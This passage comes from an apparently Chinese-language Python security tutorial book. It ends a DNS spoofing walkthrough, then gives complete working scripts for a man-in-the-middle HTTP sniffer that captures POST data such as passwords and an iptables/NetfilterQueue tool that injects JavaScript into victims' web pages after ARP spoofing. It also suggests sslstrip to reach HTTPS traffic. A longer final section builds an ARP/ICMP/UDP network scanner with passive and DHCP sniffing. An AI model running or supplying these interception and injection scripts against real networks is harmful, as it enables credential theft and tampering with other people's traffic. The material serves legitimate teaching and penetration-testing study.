no modification: www.bing.com
qname: aefd.nelreports.net
no modification: aefd.nelreports.net
qname: r.bing.com
no modification: r.bing.com
qname: login.microsoftonline.com
no modification: login.microsoftonline.com
qname: safebrowsing.googleapis.com
no modification: safebrowsing.googleapis.com
qname: login.live.com
no modification: login.live.com
qname: www2.bing.com
no modification: www2.bing.com
qname: google.com
[+] Domain: google.com
[+] Original IP: 142.251.37.46
[+] Modified (New) IP: 192.168.1.117
```

我尝试访问bing.com，它是成功的。然而，访问google.com却映射到了我的本地恶意网页！

stackoverflow.com也被转发到了httpbin.org的IP地址：

![](img/f963f2cc2113472e81a526f687cd52cf_36_0.png)

恭喜！你已经成功完成了一个并不简单的DNS欺骗攻击脚本的编写。如果你想结束攻击，只需在ARP欺骗器和DNS欺骗器脚本上按CTRL+C即可。

总结一下，这种方法在网络渗透测试人员中广泛使用，现在，你应该意识到这些攻击了。

## 嗅探HTTP数据包

### 简介

监控网络对于网络安全工程师来说总是一项有用的任务，因为它使他们能够了解网络中正在发生什么，查看和控制恶意流量等。

本节将展示如何使用Python中的Scapy嗅探网络中的HTTP数据包。

尽管还有其他工具可以捕获流量，例如Wireshark或tcpdump。由于这是一本Python书籍，我们将使用Scapy来嗅探HTTP数据包。

我们将构建的脚本背后的基本思想是持续嗅探数据包。一旦捕获到HTTP请求，我们就从该数据包中提取一些信息并打印出来。很简单吧？让我们开始吧。

在Scapy 2.4.3+中，默认支持HTTP数据包。让我们安装`colorama`以进行彩色打印：

```
bash
$ pip install colorama
```

打开一个名为`sniff_http.py`的新Python脚本，并导入必要的模块：

```
python
from scapy.all import *
from scapy.layers.http import HTTPRequest # import HTTP packet
from colorama import init, Fore

# initialize colorama
init()
# define colors
GREEN = Fore.GREEN
RED   = Fore.RED
RESET = Fore.RESET
```

我们正在使用`colorama`库定义一些颜色。

### 数据包嗅探

让我们定义处理嗅探的函数：

```
def sniff_packets(iface=None):
    """Sniff 80 port packets with `iface`, if None (default), then the
    scapy's default interface is used"""
    if iface:
        # port 80 for http (generally), `process_packet` is the callback
        sniff(filter="port 80", prn=process_packet, iface=iface, store=False)
    else:
        # sniff with default interface
        sniff(filter="port 80", prn=process_packet, store=False)
```

你可能注意到，我们在这里指定了端口80。这是因为HTTP的标准端口是80，所以我们已经过滤掉了不需要的数据包。

我们将`process_packet()`函数作为回调传递给`sniff()`函数，每当嗅探到一个数据包时就会调用它，并将该数据包作为参数。让我们实现它：

```
def process_packet(packet):
    """This function is executed whenever a packet is sniffed"""
    if packet.haslayer(HTTPRequest):
        # if this packet is an HTTP Request, get the requested URL
        url = packet[HTTPRequest].Host.decode() + packet[HTTPRequest].Path.decode()
        # get the requester's IP Address
        ip = packet[IP].src
        # get the request method
        method = packet[HTTPRequest].Method.decode()
        print(f"\n{GREEN}[+] {ip} Requested {url} with {method}{RESET}")
        if show_raw and packet.haslayer(Raw) and method == "POST":
            # if show_raw flag is enabled, has raw data, and the requested method is "POST", then show raw
            print(f"\n{RED}[*] Some useful Raw data: {packet[Raw].load}{RESET}")
```

我们在这里提取了请求的URL、请求者的IP和请求方法，但不要局限于此。尝试使用`packet.show()`方法打印整个HTTP请求数据包，你会看到可以从中提取的大量信息。

不用担心`show_raw`变量；它只是一个全局标志，指示我们是否打印POST原始数据，例如密码、搜索查询等。我们将在脚本的参数中传递它。

现在让我们实现主代码：

```
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="HTTP Packet Sniffer, this is useful when you're a man in the middle." \n                                    + "It is suggested that you run arp spoof before you use this script, otherwise it'll sniff your local browsing packets")
    parser.add_argument("-i", "--iface", help="Interface to use, default is scapy's default interface")
    parser.add_argument("--show-raw", dest="show_raw", action="store_true", help="Whether to print POST raw data, such as passwords, search queries, etc.")
    # parse arguments
    args = parser.parse_args()
    iface = args.iface
    show_raw = args.show_raw
    # start sniffing
    sniff_packets(iface)
```

### 运行代码

很好。在我们运行这个之前，我们必须处于中间人位置。因此，让我们对目标机器运行ARP欺骗脚本：

```
root@rockikz:~# python3 arp_spoofer.py 192.168.1.100 192.168.1.1 --verbose
[!] Enabling IP Routing...
[+] IP Routing Enabled.
[+] Sent to 192.168.1.100 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.100 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.100 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.100 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.100 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.100 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.100 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.100 is-at 64:70:02:07:40:50
```

在我的例子中，网关IP是`192.168.1.1`，目标IP是`192.168.1.100`。你可以使用我们构建的网络扫描器或路由器Web界面来获取IP地址。

现在让我们运行`sniff_http.py`：

```
$ python http_sniffer.py -i wlan0 --show-raw
```

在`192.168.1.100`（我的Windows机器）上浏览互联网后，我在攻击机器上得到了这个输出：

```
[+] 192.168.1.100 Requested google.com/ with GET
[+] 192.168.1.100 Requested www.google.com/ with GET
[+] 192.168.1.100 Requested www.thepythoncode.com/ with GET
[+] 192.168.1.100 Requested www.thepythoncode.com/contact with GET
```

很酷，对吧？请注意，你也可以使用`sslstrip`来扩展它，以便也能嗅探HTTPS请求！

好了，这就是如何在网络中嗅探数据包的快速演示。不过，这是一个例子。你可以随意修改代码并进行实验！

在下一节中，我们将看到如何将代码注入HTTP响应；继续加油！

## 将代码注入HTTP响应

### 入门

在本节中，你将学习如何使用Python中的Scapy库将Javascript（甚至HTML和CSS）代码注入网络中的HTTP数据包。

我们将使用`NetfilterQueue`，它需要`iptables`命令。因此，你必须使用Linux机器才能工作；通常首选Kali。

如果你还没有安装它们：

```
$ pip install scapy==2.4.5 netfilterqueue colorama
```

`NetfilterQueue`提供了对Linux上`iptables`规则匹配的数据包的访问。因此，可以修改、丢弃、接受或重新排序数据包。

首先，让我们在`code_injector.py`脚本中导入库并初始化颜色：

```
from scapy.all import *
from colorama import init, Fore
import netfilterqueue
import re

init()
# define colors
GREEN = Fore.GREEN
RESET = Fore.RESET
```

### 修改数据包

接下来，要绑定到`NetfilterQueue`，我们必须创建一个接受数据包作为参数的函数，我们将在那里修改数据包。这个函数会很长，因此分成两部分部分：

```python
def process_packet(packet):
    """每当嗅探到一个数据包时，此函数就会执行"""
    # 将 netfilterqueue 数据包转换为 Scapy 数据包
    spacket = IP(packet.get_payload())
    if spacket.haslayer(Raw) and spacket.haslayer(TCP):
        if spacket[TCP].dport == 80: # HTTP 请求
            print(f"[*] 检测到从 {spacket[IP].src} 到 {spacket[IP].dst} 的 HTTP 请求")
            try:
                load = spacket[Raw].load.decode()
            except Exception as e:
                # 原始数据无法解码，显然不是 HTML
                # 转发数据包并退出函数
                packet.accept()
                return
            # 从 HTTP 请求中移除 Accept-Encoding 头部
            new_load = re.sub(r"Accept-Encoding:.*\r\n", "", load)
            # 设置新数据
            spacket[Raw].load = new_load
            # 将 IP 长度头部、IP 和 TCP 的校验和设置为 None
            # 这样 Scapy 会自动重新计算它们
            spacket[IP].len = None
            spacket[IP].chksum = None
            spacket[TCP].chksum = None
            # 将修改后的 Scapy 数据包设置回 netfilterqueue 数据包
            packet.set_payload(bytes(spacket))
```

这只是函数的一半：

- 首先，我们通过将 `packet.get_payload()` 包装在 `IP()` 数据包中，将我们的 `Netfilterqueue` 数据包转换为 Scapy 数据包。
- 如果数据包是带有 `TCP` 层的 `Raw` 层（某种数据），并且目标端口是 80，那么它肯定是一个 HTTP 请求。
- 在 HTTP 请求中，我们查找 `Accept-Encoding` 头部；如果存在，我们就简单地移除它，这样我们就能以原始 HTML 代码的形式获取 HTTP 响应，而不是某种压缩格式，例如 `gzip`。
- 我们还将 IP 数据包的长度以及 `TCP` 和 `IP` 层的校验和设置为 `None`，这样 Scapy 会自动重新计算它们。

接下来，是检测 HTTP 响应的另一部分：

```python
if spacket[TCP].sport == 80:
    # HTTP 响应
    print(f"[*] 检测到从 {spacket[IP].src} 到 {spacket[IP].dst} 的 HTTP 响应")
    try:
        load = spacket[Raw].load.decode()
    except:
        packet.accept()
        return
    # 如果你想调试并查看 HTML 数据
    # print("Load:", load)
    # 要添加的 Javascript 代码，可以随意添加任何 Javascript 代码
    added_text = "<script>alert('Javascript 注入成功！');</script>"
    # 或者你也可以添加 HTML！
    # added_text = "<p><b>HTML 注入成功！</b></p>"
    # 计算字节长度，每个字符对应一个字节
    added_text_length = len(added_text)
    # 将 </body> 标签替换为添加的文本加上 </body>
    load = load.replace("</body>", added_text + "</body>")
    if "Content-Length" in load:
        # 如果 Content-Length 头部可用
        # 获取旧的 Content-Length 值
        content_length = int(re.search(r"Content-Length: (\d+)\r\n", load).group(1))
        # 通过添加注入代码的长度来重新计算内容长度
        new_content_length = content_length + added_text_length
        # 将新的内容长度替换到头部
        load = re.sub(r"Content-Length: .*\r\n", f"Content-Length: {new_content_length}\r\n", load)
    # 如果注入成功，打印一条消息
    if added_text in load:
        print(f"{GREEN}[+] 成功将代码注入到 {spacket[IP].dst}{RESET}")
    # 如果你想调试并查看修改后的 HTML 数据
    # print("Load:", load)
    # 设置新数据
    spacket[Raw].load = load
    # 将 IP 长度头部、IP 和 TCP 的校验和设置为 None
    # 这样 Scapy 会自动重新计算它们
    spacket[IP].len = None
    spacket[IP].chksum = None
    spacket[TCP].chksum = None
    # 将修改后的 Scapy 数据包设置回 netfilterqueue 数据包
    packet.set_payload(bytes(spacket))
# 接受所有数据包
packet.accept()
```

现在，如果源端口是 80，那么它就是一个 HTTP 响应，这正是我们应该注入代码的地方：

- 首先，我们从数据包的 `load` 属性中提取 HTTP 响应中的 HTML 内容。
- 其次，由于每个 HTML 代码都有封闭的 `body` 标签（`</body>`），我们可以简单地将其替换为注入的代码（例如 JS），并在末尾追加 `</body>`。
- 在修改 `load` 变量之后，我们需要重新计算 HTTP 响应中发送的 `Content-Length` 头部；我们将注入代码的长度加到原始长度上，并使用 `re.sub()` 函数将其设置回去。如果文本在 `load` 中，我们会打印一条绿色消息，表明我们已成功修改了 HTTP 响应的 HTML。
- 此外，我们像之前一样设置 `load` 并移除长度和校验和，这样 Scapy 会重新计算它们。
- 最后，我们将修改后的 Scapy 数据包设置到 `NetfilterQueue` 数据包，并使用 `packet.accept()` 接受所有转发的数据包。

现在我们的函数准备好了，让我们运行队列：

```python
if __name__ == "__main__":
    QUEUE_NUM = 0
    # 插入 iptables FORWARD 规则
    os.system(f"iptables -I FORWARD -j NFQUEUE --queue-num {QUEUE_NUM}")
    # 初始化队列
    queue = netfilterqueue.NetfilterQueue()
    try:
        # 将队列号 0 绑定到 process_packet() 函数
        queue.bind(0, process_packet)
        # 启动过滤队列
        queue.run()
    except KeyboardInterrupt:
        # 移除 iptables FORWARD 规则
        os.system(f"iptables --flush")
        print("[-] 检测到 CTRL+C，正在退出...")
        exit(0)
```

实例化 `NetfilterQueue()` 之后，我们将之前定义的函数绑定到队列号 0，然后运行队列。

就像在 DNS 欺骗脚本中一样，我们插入 `iptables` FORWARD 规则，以便将数据包转发到我们的 Python 代码。

当检测到 CTRL+C 时，我们只需使用 `--flush` 移除刚刚添加的 `iptables` 规则。

### 运行代码

和之前一样，我们需要先对目标进行 ARP 欺骗：

```bash
$ python arp_spoofer.py 192.168.43.112 192.168.43.1
```

这次，目标的 IP 是 `192.168.43.112`，网关是 `192.168.43.1`。

现在，我们只需运行我们的 `code_injector.py`：

```bash
$ python code_injector.py
```

现在，前往目标机器并浏览任何 HTTP 网站，例如 http://ptsv2.com/ 或 http://httpbin.org，你会在攻击者的机器上看到类似这样的内容：

```
[*] 检测到从 216.239.38.21 到 192.168.43.112 的 HTTP 响应
[*] 检测到从 216.239.38.21 到 192.168.43.112 的 HTTP 响应
[*] 检测到从 216.239.38.21 到 192.168.43.112 的 HTTP 响应
[*] 检测到从 216.239.38.21 到 192.168.43.112 的 HTTP 响应
[*] 检测到从 216.239.38.21 到 192.168.43.112 的 HTTP 响应
[+] 成功将代码注入到 192.168.43.112
[*] 检测到从 216.239.38.21 到 192.168.43.112 的 HTTP 响应
[*] 检测到从 216.239.38.21 到 192.168.43.112 的 HTTP 响应
[*] 检测到从 216.239.38.21 到 192.168.43.112 的 HTTP 响应
[*] 检测到从 216.239.38.21 到 192.168.43.112 的 HTTP 响应
```

在目标机器的浏览器上，你会看到我们注入的警报：

![](img/f963f2cc2113472e81a526f687cd52cf_41_0.png)

如果你查看页面源代码，也会看到注入的代码：

![](img/f963f2cc2113472e81a526f687cd52cf_41_1.png)

太棒了！现在你不再局限于此！你可以注入 HTML 和 CSS，并替换标题、样式、图像等等；限制在于你的想象力。

真正的黑客可以注入恶意的 Javascript 代码来窃取你的凭证以及许多其他技术。

当你完成攻击时，别忘了停止脚本以及 ARP 欺骗。

请注意，代码仅适用于 HTTP 网站，就像在嗅探 HTTP 数据包部分一样。如果你想让它适用于 HTTPS，可以考虑使用 `sslstrip` 等工具将目标机器从 HTTPS 降级到 HTTP，尽管它并非适用于所有 HTTPS 网站。

## 高级网络扫描器

在本节中，我们将扩展本章开头构建的网络扫描器，以添加以下功能：

- **检测当前网络**：自动检测用户连接的网关、子网和掩码。
- **被动嗅探**：被动嗅探网络中的数据包，并将任何新检测到的设备添加到我们的列表中。
- **在线 IP 扫描**：能够对任何在线 IP 地址范围进行 IP 扫描。
- **UDP 和 ICMP 扫描**：除了我们使用的 ARP 扫描外，高级网络扫描器还具有 UDP 和 ICMP 扫描，以增加更多的健壮性，因为某些设备可能不会响应 ARP 数据包。
- **DHCP 监听**：当设备通过 DHCP 数据包连接到网络时，添加其主机名。

值得注意的是，你将能够在任何平台上运行高级网络扫描器，包括 Windows。我已经在 Windows 10 和 Kali Linux 上测试过它，在这两种环境中都运行得非常好。

我们将广泛使用 `threading` 模块；嗅探器应该在一个单独的线程中运行，UDP 和 ICMP 扫描器以及 DHCP 监听器也是如此。

除此之外，你还有机会学习 Python 内置标准库中提供的一个方便模块，即 `ipaddress`。

`ipaddress` 模块提供了轻松操作和生成 IP 地址的能力；我会在讲解过程中解释一切。

除了 Scapy 库，我们还需要安装 `pandas`，以便轻松打印和处理网络设备数据：

```bash
$ pip install pandas
```

这个程序的代码是最长的，有超过 500 行代码，使用了六个模块。首先，打开一个名为 `advanced_network_scanner.py` 的新 Python 文件，并导入必要的库：

```python
from scapy.all import *
import ipaddress
import threading
import time
import pandas as pd
import logging
log = logging.getLogger("scapy.runtime")
log.setLevel(logging.ERROR) # 移除 scapy 警告
```

由于我们将使用线程，因此我们需要一个锁来一次只打印一个：

```python
# 打印锁，避免打印重叠
print_lock = threading.Lock()
# 每个块的 IP 地址数量
NUM_IPS_PER_CHUNK = 10
```

每当一个线程想要打印到控制台时，就会获取 `print_lock`，这样我们就可以避免线程同时打印导致的打印重叠。

当在 Python 中使用 `with` 语句获取锁时，所有其他线程尝试获取锁的尝试都会被阻塞，直到它被释放（退出 `with` 语句）。

`NUM_IPS_PER_CHUNK` 常量是 ICMP 和 UDP 扫描器使用的每个线程扫描的 IP 地址数量，数量越少，生成的线程就越多，因此扫描速度就越快。

### 实现扫描功能

接下来，让我们定义用于扫描网络的三个主要函数，首先从ARP扫描器开始，它与本章前面章节中简单网络扫描器的做法类似：

```python
# a function to arping a network or single ip
def get_connected_devices_arp(ip, timeout=3):
    # create a list to store the connected devices
    connected_devices = []
    # create an arp request
    arp_request = Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip)
    # send the packet and receive a response
    answered_list = srp(arp_request, timeout=timeout, verbose=False)[0]
    # parse the response
    for element in answered_list:
        # create a dictionary to store the ip and mac address
        # and add it to the list
        connected_devices.append({"ip": element[1].psrc, "mac": element[1].hwsrc, "hostname": None, "vendor_id": None})
    # return the list of connected devices
    return connected_devices
```

正如我们之前所做的，我们向所有设备发送ARP请求并等待ARP回复。

接下来，让我们创建一个用于发送ICMP回显请求的函数：

```python
# a function to scan a network via ICMP
def get_connected_devices_icmp(ip, timeout=3):
    # with print_lock:
    #     print(f"[*] Scanning {ip} using ICMP")
    # create a list to store the connected devices
    connected_devices = []
    # create an ICMP packet
    icmp_packet = IP(dst=ip)/ICMP()
    # send the packet and receive a response
    response = sr1(icmp_packet, timeout=timeout, verbose=False)
    # check if the response is not None
    if response is not None:
        # create a dictionary to store the ip and mac address
        # with print_lock:
        #     print(f"[*] ICMP response from {response.src}")
        # add the device to the list
        connected_devices.append({"ip": response.src, "mac": None, "hostname": None, "vendor_id": None})
    # return the list of connected devices
    return connected_devices
```

此函数接收参数中的IP地址，并返回一个已连接设备的列表。当然，如果`ip`是存活的，将只返回一个IP地址，否则返回空列表。

上述代码执行的操作与`ping`命令完全相同，只是使用Scapy以编程方式实现。

接下来，下面是负责通过UDP扫描IP地址的函数：

```python
# a function to scan a network via UDP
def get_connected_devices_udp(ip, timeout=3):
    # with print_lock:
    #     print(f"[*] Scanning {ip} using UDP")
    # create a list to store the connected devices
    connected_devices = []
    # create a UDP packet
    udp_packet = IP(dst=ip)/UDP(dport=0)
    # send the packet and receive a response
    response = sr1(udp_packet, timeout=timeout, verbose=False)
    # check if the response is not None
    if response is not None:
        # create a dictionary to store the ip and mac address
        # with print_lock:
        #     print(f"[*] UDP response from {response.src}")
        # add the new device to the list
        connected_devices.append({"ip": response.src, "mac": None, "hostname": None, "vendor_id": None})
    # return the list of connected devices
    return connected_devices
```

上述函数使用UDP协议对关闭的端口进行ping操作（端口0是最可能关闭的端口），这会从存活主机产生ICMP端口不可达错误，如[Scapy文档](https://scapy.readthedocs.io/)中所示。

### 编写实用函数

接下来，我们需要为我们的网络扫描器定义许多实用函数；有些函数虽然枯燥但必不可少。让我们从一个发送ARP请求以获取网络中特定IP地址的MAC地址的函数开始：

```python
def get_mac(ip, timeout=3):
    """Returns the MAC address of a device"""
    connected_device = get_connected_devices_arp(ip, timeout)
    # check if the connected device list is not empty
    if connected_device:
        try:
            # return the mac address
            return connected_device[0]["mac"]
        except (IndexError, KeyError):
            # if no response was received, return None
            return None
```

我们使用之前定义的`get_connected_devices_arp()`函数来获取已连接的设备，并从中提取MAC地址。

接下来，让我们创建一个将子网（使用CIDR表示法）转换为该子网下IP地址列表的函数：

```python
# a function to get a list of IP addresses from a subnet
def get_ip_subnet(subnet):
    # create a list to store the ip addresses
    ip_subnet = []
    # loop through the ip addresses in the subnet
    for ip_int in ipaddress.IPv4Network(subnet):
        # add the ip address to the list
        ip_subnet.append(str(ip_int))
    # return the list of ip addresses
    return ip_subnet
```

我们将在ICMP和UDP扫描器中使用此函数，以便将IP地址分配到我们将要生成的线程中。

这是我们第一次使用`ipaddress`模块。这里，我们使用`IPv4Network()`类来表示一个32位的IPv4网络。它接受子网作为地址。例如，`192.168.1.0/24`是该类可接受的子网。

`IPv4Network()`的妙处在于我们可以遍历它并提取该子网下的所有IP地址。以我们的例子为例，`192.168.1.0/24`将返回从`192.168.1.0`到`192.168.1.255`的所有IP地址；我们将它们存储在`ip_subnet`列表中，然后返回。

我们的下一个实用函数是一个提取网络设置信息的函数：网关IP、子网和网络掩码：

```python
# a function to get the gateway, subnet, and netmask
def get_gateway_subnet_netmask(iface):
    """Returns the gateway, subnet, and netmask"""
    # get the interface name based on the OS
    iface_name = iface.network_name if os.name == "nt" else iface
    # get the routes for the interface
    routes = [ route for route in conf.route.routes if route[3] == iface_name ]
    subnet, gateway, netmask = None, None, None
    # loop through the routes
    for route in routes:
        if route[2] != "0.0.0.0":
            gateway = route[2]
        elif str(ipaddress.IPv4Address(route[0])).endswith(".0"):
            subnet = str(ipaddress.IPv4Address(route[0]))
            netmask = str(ipaddress.IPv4Address(route[1]))
            break
    return gateway, subnet, netmask
```

此函数为给定的接口名称提取上述信息，因此如果你的网卡连接到特定网络，它会使用Scapy获取网关IP、子网和网络掩码。当用户未指定时，我们将使用此作为默认扫描子网。

Scapy中的网络掩码采用点分十进制格式（例如255.255.255.0），我们需要一种方法将其转换为CIDR表示法（例如/24），以便我们可以使用上面的`get_ip_subnet()`来获取IP地址。因此，下面的函数将点分十进制掩码转换为二进制，并计算其中1的个数，从而得到CIDR格式的掩码：

```python
# a function to convert netmask from dotted decimal to CIDR
def netmask_to_cidr(netmask):
    """Converts netmask from dotted decimal to CIDR"""
    binary_str = ""
    for octet in netmask.split("."):
        # convert the octet to binary
        binary_str += bin(int(octet))[2:].zfill(8)
    # return the number of 1s in the binary string
    return str(len(binary_str.rstrip("0")))
```

接下来，我定义三个用于验证IP地址的函数，第一个用于验证子网：

```python
def is_valid_subnet_cidr(subnet_cidr):
    """Determines whether a string is a valid <subnet>/<cidr> address"""
    try:
        # split the subnet and cidr
        subnet, cidr = subnet_cidr.split("/")
        # check if the cidr is valid
        if not 0 <= int(cidr) <= 32:
            return False
        # check if the subnet is valid
        ipaddress.IPv4Network(subnet_cidr) # throws ValueError if invalid
        # return True if the subnet and cidr are valid
        return True
    except ValueError:
        # return False if the subnet and cidr are not valid
        return False
```

上述函数在子网采用CIDR表示法时返回True，否则返回False。

其次，一个用于验证IP地址范围的函数：

```python
# a function to validate an ip address range
def is_valid_ip_range(ip_range):
    """Determines whether a string is a valid <start>-<end> IP address range"""
    try:
        # split the start and end ip addresses
        start, end = ip_range.split("-")
        # check if the start and end ip addresses are valid
        if not is_valid_ip(start) or not is_valid_ip(end):
```

### 创建扫描器类

既然我们已经编写了所有实用函数，现在让我们从扫描器开始。首先是 `ARPScanner` 类：

```python
class ARPScanner(threading.Thread):
    def __init__(self, subnets, timeout=3, interval=60):
        super().__init__()
        self.subnets = subnets
        self.timeout = timeout
        self.interval = interval
        # set a name for the thread
        self.name = f"ARPScanner-{subnets}-{timeout}-{interval}"
        self.connected_devices = []
        self.lock = threading.Lock()

    def run(self):
        try:
            while True:
                for subnet in self.subnets:
                    connected_devices = get_connected_devices_arp(subnet, self.timeout)
                    with self.lock:
                        self.connected_devices += connected_devices
                # with print_lock:
                #     print(f"[+] Got {len(self.connected_devices)} devices from {self.subnets} using ARP")
                time.sleep(self.interval)
        except KeyboardInterrupt:
            print(f"[-] Stopping {self.name}")
            return
```

这个类（以及即将出现的其他类）扩展了 `threading` 模块中的 `Thread` 类，表明它不会在主线程中运行，而是在一个单独的线程中运行。

该类接收 `subnets` 列表、以秒为单位的 `timeout` 和 `interval`（同样以秒为单位），后者指示下一次扫描何时执行。

当我们从类外部调用 `.start()` 时，底层会调用 `run()` 函数。在 `ARPScanner` 的 `run()` 方法中，我们遍历子网列表，扫描每个子网中的连接设备（使用我们之前定义的 `get_connected_devices_arp()` 函数），并将它们添加到我们的 `connected_devices` 列表中。

我们保持在一个 `while` 循环中运行，并在完成后休眠 `self.interval` 秒。

当然，你可能会想这段代码是否永远不会停止，是的，你是对的。然而，生成 ARP 扫描器的线程将是一个守护线程，这意味着它会在主线程结束时结束（例如，当我们点击 CTRL+C 时）。

接下来，我们的 ICMP 和 UDP 扫描器的大部分代码是相同的。因此，我编写了一个包含两者共同点的父类：

```python
# abstract scanner class
class Scanner(threading.Thread):
    def __init__(self, subnets, timeout=3, interval=60):
        super().__init__()
        self.subnets = subnets
        self.timeout = timeout
        self.interval = interval
        self.connected_devices = []
        self.lock = threading.Lock()

    def get_connected_devices(self, ip_address):
        # this method should be implemented in the child class
        raise NotImplementedError("This method should be implemented in UDPScanner or ICMPScanner")

    def run(self):
        while True:
            for subnet in self.subnets:
                # get the ip addresses from the subnet
                ip_addresses = get_ip_subnet(subnet)
                # split the ip addresses into chunks for threading
                ip_addresses_chunks = [ip_addresses[i:i+NUM_IPS_PER_CHUNK] for i in range(0, len(ip_addresses), NUM_IPS_PER_CHUNK)]
                # create a list to store the threads
                threads = []
                # loop through the ip addresses chunks
                for ip_addresses_chunk in ip_addresses_chunks:
                    # create a thread
                    thread = threading.Thread(target=self.scan, args=(ip_addresses_chunk,))
                    # add the thread to the list
                    threads.append(thread)
                    # start the thread
                    thread.start()
                # loop through the threads
                for thread in threads:
                    # join the thread, maybe this loop should be deleted as the other subnet is waiting
                    # (if there are multiple subnets)
                    thread.join()
            time.sleep(self.interval)

    def scan(self, ip_addresses):
        for ip_address in ip_addresses:
            connected_devices = self.get_connected_devices(ip_address)
            with self.lock:
                self.connected_devices += connected_devices
```

UDP 和 ICMP 扫描器的主要区别在于 `get_connected_devices()` 方法。因此，在父类中，我抛出一个 `NotImplementedError` 来表明这个类根本不应该被实例化。

`run()` 方法与 ARP 扫描器非常相似。然而，我们使用我们的 `get_ip_subnet()` 实用函数来获取要扫描的 IP 地址列表；然后我们将这些 IP 地址分成块，以生成多个线程来扫描它们。我们同样休眠 `self.interval` 秒并重复相同的操作。

`scan()` 方法遍历 IP 地址，并通过调用 `self.get_connected_devices()` 方法（稍后由 ICMP 和 UDP 扫描器类实现）来扫描每个 IP。之后，它将连接的设备添加到 `self.connected_devices` 属性中。

接下来，让我们编写 `ICMPScanner()` 和 `UDPScanner()` 类：

```python
class ICMPScanner(Scanner):
    def __init__(self, subnets, timeout=3, interval=60):
        super().__init__(subnets, timeout, interval)
        # set a name for the thread
        self.name = f"ICMPScanner-{subnets}-{timeout}-{interval}"

    def get_connected_devices(self, ip_address):
        return get_connected_devices_icmp(ip_address, self.timeout)

class UDPScanner(Scanner):
    def __init__(self, subnets, timeout=3, interval=60):
        super().__init__(subnets, timeout, interval)
        # set a name for the thread
        self.name = f"UDPScanner-{subnets}-{timeout}-{interval}"

    def get_connected_devices(self, ip_address):
        return get_connected_devices_udp(ip_address, self.timeout)
```

我们只是为线程添加了一个 `name` 并重写了 `get_connected_devices()` 方法。每个类都使用自己的扫描函数。

除了 ARP、UDP 和 ICMP 扫描器，被动监控是发现连接设备的另一种有用方式。换句话说，持续嗅探网络中的数据包并搜索在网络中通信的设备。

因此，另一个用于被动监控的类：

```python
class PassiveSniffer(threading.Thread):
    def __init__(self, subnets):
        super().__init__()
        self.subnets = subnets
        self.connected_devices = []
        self.lock = threading.Lock()
        self.networks = [ ipaddress.IPv4Network(subnet) for subnet in self.subnets ]
        # add stop event
        self.stop_sniff = threading.Event()

    def run(self):
        sniff(
            prn=self.process_packet, # function to process the packet
```

## PassiveSniffer 类

```python
store=0,  # don't store packets in memory
stop_filter=self.stop_sniffer,  # stop sniffing when stop_sniff is set
)

def process_packet(self, packet):
    # check if the packet has an IP layer
    if packet.haslayer(IP):
        # get the source ip address
        src_ip = packet[IP].src
        # check if the source ip address is in the subnets
        if self.is_ip_in_network(src_ip):
            # get the mac address
            src_mac = packet[Ether].src
            # create a dictionary to store the device info
            device = {"ip": src_ip, "mac": src_mac, "hostname": None, "vendor_id": None}
            # add the device to the list
            if device not in self.connected_devices:
                with self.lock:
                    self.connected_devices.append(device)
            # with print_lock:
            #     print(f"[+] Found {src_ip} using passive sniffing")
    # looking for DHCP packets
    if packet.haslayer(DHCP):
        # initialize these variables to None at first
        target_mac, requested_ip, hostname, vendor_id = [None] * 4
        # get the MAC address of the requester
        if packet.haslayer(Ether):
            target_mac = packet.getlayer(Ether).src
        # get the DHCP options
        dhcp_options = packet[DHCP].options
        for item in dhcp_options:
            try:
                label, value = item
            except ValueError:
                continue
            if label == "requested_addr":
                requested_ip = value
            elif label == "hostname":
                # get the hostname of the device
                hostname = value.decode()
            elif label == "vendor_class_id":
                # get the vendor ID
                vendor_id = value.decode()
        # create a dictionary to store the device info
        device = {"ip": requested_ip, "mac": target_mac, "hostname": hostname, "vendor_id": vendor_id}
        with print_lock:
            print(f"[+] Found {requested_ip} using DHCP: {device}")
        # add the device to the list
        if device not in self.connected_devices:
            with self.lock:
                self.connected_devices.append(device)

def is_ip_in_network(self, ip):
    # check if the ip address is in the subnet
    for network in self.networks:
        if ipaddress.IPv4Address(ip) in network:
            return True
    return False

def join(self):
    # set the stop sniff event
    self.stop_sniff.set()
    # join the thread
    super().join()

def stop_sniffer(self, packet):
    return self.stop_sniff.is_set()
```

这个类很独特；它不在网络中发送任何数据包，只负责监听。

`process_packet()` 方法会查找 IP 数据包，并检查该数据包的源 IP 是否在我们试图扫描的网络中（使用 `self.is_ip_in_network()` 方法）。如果是，我们将其添加到 `self.connected_devices` 中。

这里还包含 DHCP 监听功能。在 `process_packet()` 方法的第二个 `if` 语句中，我们查找包含尝试连接网络的设备信息的 DHCP 数据包。如果成功捕获，我们将信息添加到 `self.connected_devices` 列表属性中。

这个类不会作为守护线程运行。因此，必须调用 `join()` 方法来停止嗅探器。我们借助 `threading.Event()` 来实现这一点；我们将其传递给 `sniff()` 函数的 `stop_filter` 属性。如果事件被设置（通过调用 `.set()` 方法），`is_set()` 函数将返回 `False`，从而停止嗅探；这是一种在不强制中断的情况下停止嗅探的好方法。

## NetworkScanner 类

对于我们的最后一个类，我们需要一个将所有已定义的扫描器组合成一个类的类，这样我们只需调用一次，它就能根据传递的参数为我们执行扫描：

```python
# an aggregator class between scanners
class NetworkScanner(threading.Thread):
    def __init__(self, subnets, timeout=3, **kwargs):
        super().__init__()
        self.subnets = subnets
        self.timeout = timeout
        self.daemon = True
        self.connected_devices = pd.DataFrame(columns=["ip", "mac"])
        self.arscanner_interval = kwargs.get("arscanner_interval", 60)
        self.udpscanner_interval = kwargs.get("udpscanner_interval", 60)
        self.icmpscanner_interval = kwargs.get("icmpscanner_interval", 60)
        self.interval = kwargs.get("interval", 5)
        self.lock = threading.Lock()
        # create a list to store the threads
        self.threads = []

    def run(self):
        # create a dataframe to store the connected devices
        connected_devices = pd.DataFrame(columns=["ip", "mac"])
        # create a thread for the ARP scanner
        if self.arscanner_interval:
            thread = ARPScanner(self.subnets, self.timeout, self.arscanner_interval)
